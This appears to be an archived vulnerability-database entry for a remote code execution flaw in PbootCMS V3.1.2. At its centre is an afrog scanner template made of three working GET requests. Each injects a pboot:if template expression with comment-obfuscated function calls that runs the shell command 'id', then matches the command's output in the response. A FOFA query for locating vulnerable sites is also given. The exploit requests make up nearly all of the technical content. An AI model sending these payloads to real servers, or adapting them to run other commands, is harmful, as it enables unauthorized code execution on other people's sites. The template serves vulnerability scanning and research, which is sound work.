---
title: 'pbootcms-v3.1.2-rce: Pbootcms V3.1.2 RCE'
cve: ''
severity: 高危
type: ''
vendor: pbootcms
product: Pbootcms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/pbootcms-v3.1.2-rce.yaml
biupoc_url: https://poc.biu.life/ti/dT0AalVWgCV3i4oM-Goi5GWYr3kVSHUSB8lJaypu9hR6SNpOPCvJhCfTYmwD7hiNawLSHEMQXQ
references:
- https://nvd.nist.gov/vuln/detail/CVE-2022-32417
- https://www.sentinelone.com/vulnerability-database/cve-2022-32417/
- https://github.com/advisories/GHSA-cf3r-m6x2-g3r5
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/PbootCMS-V3.1.2-%E6%AD%A3%E5%88%99%E7%BB%95%E8%BF%87-RCE-%E6%BC%8F%E6%B4%9E.md
- https://susec.me/2021/11/22/pboot-cms-V3-1-2-%E8%99%9A%E5%81%87%E7%9A%84%E6%97%A0%E6%96%87%E4%BB%B6%E8%90%BD%E5%9C%B0RCE/
- https://feedly.com/cve/vendors/pbootcms
- https://www.cnblogs.com/FallenStar/articles/17368095.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/PbootCMS/PbootCMS%20v3.0.1%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
---

# pbootcms-v3.1.2-rce: Pbootcms V3.1.2 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dT0AalVWgCV3i4oM-Goi5GWYr3kVSHUSB8lJaypu9hR6SNpOPCvJhCfTYmwD7hiNawLSHEMQXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Pbootcms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

pbootcms-V3.1.2fofa: app="pbootcms"

## PoC

```yaml
id: pbootcms-v3.1.2-rce

info:
  name: Pbootcms V3.1.2 RCE
  author: Air
  severity: critical
  verified: false
  description: |-
    pbootcms-V3.1.2
    fofa: app="pbootcms"
  reference:
    - https://susec.me/2021/11/22/pboot-cms-V3-1-2-%E8%99%9A%E5%81%87%E7%9A%84%E6%97%A0%E6%96%87%E4%BB%B6%E8%90%BD%E5%9C%B0RCE/#x-%E6%9C%89%E5%85%B3%E8%A5%BF%E6%B9%96%E8%AE%BA%E5%89%8D%E7%9A%84%E5%87%BA%E7%8E%B0%E6%96%87%E4%BB%B6%E8%90%BD%E5%9C%B0%E8%84%9A%E6%9C%AC%E6%94%BB%E5%87%BB
  tags: pbootcms,pboot,rce
  created: 2023/11/22

rules:
  r0:
    request:
      method: GET
      path: /index.php/?suanve=}{pboot:if((get_lg/*suanve-*/())/**/(get_backurl/*suanve-*/()))}123321suanve{/pboot:if}&backurl=;id
      headers:
        Cookie: "XDEBUG_SESSIO1N=17340;lg=system;PbootSystem=8g1gcjum9vbcbqeh6epc5hlloa"
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /index.php/keyword?keyword=}{pboot:if((get_lg/*suanve-*/())/**/(get_backurl/*suanve-*/()))}123321suanve{/pboot:if}&backurl=;id
      headers:
        Cookie: "XDEBUG_SESSIO1N=17340;lg=system;PbootSystem=8g1gcjum9vbcbqeh6epc5hlloa"
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
  r2:
    request:
      method: GET
      path: /?member/login/?suanve=}{pboot:if((get_lg/*suanve-*/())/**/(get_backurl/*suanve-*/()))}123321suanve{/pboot:if}&backurl=;id
      headers:
        Cookie: "XDEBUG_SESSIO1N=17340;lg=system;PbootSystem=8g1gcjum9vbcbqeh6epc5hlloa"
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_pbootcms-v3-1-2-rce-pbootcms-v3-1-2-rce.yaml`](../../pocs/2025/2025_pbootcms-v3-1-2-rce-pbootcms-v3-1-2-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/pbootcms-v3.1.2-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2022-32417
- https://www.sentinelone.com/vulnerability-database/cve-2022-32417/
- https://github.com/advisories/GHSA-cf3r-m6x2-g3r5
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/PbootCMS-V3.1.2-%E6%AD%A3%E5%88%99%E7%BB%95%E8%BF%87-RCE-%E6%BC%8F%E6%B4%9E.md
- https://susec.me/2021/11/22/pboot-cms-V3-1-2-%E8%99%9A%E5%81%87%E7%9A%84%E6%97%A0%E6%96%87%E4%BB%B6%E8%90%BD%E5%9C%B0RCE/
- https://feedly.com/cve/vendors/pbootcms
- https://www.cnblogs.com/FallenStar/articles/17368095.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/PbootCMS/PbootCMS%20v3.0.1%20%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
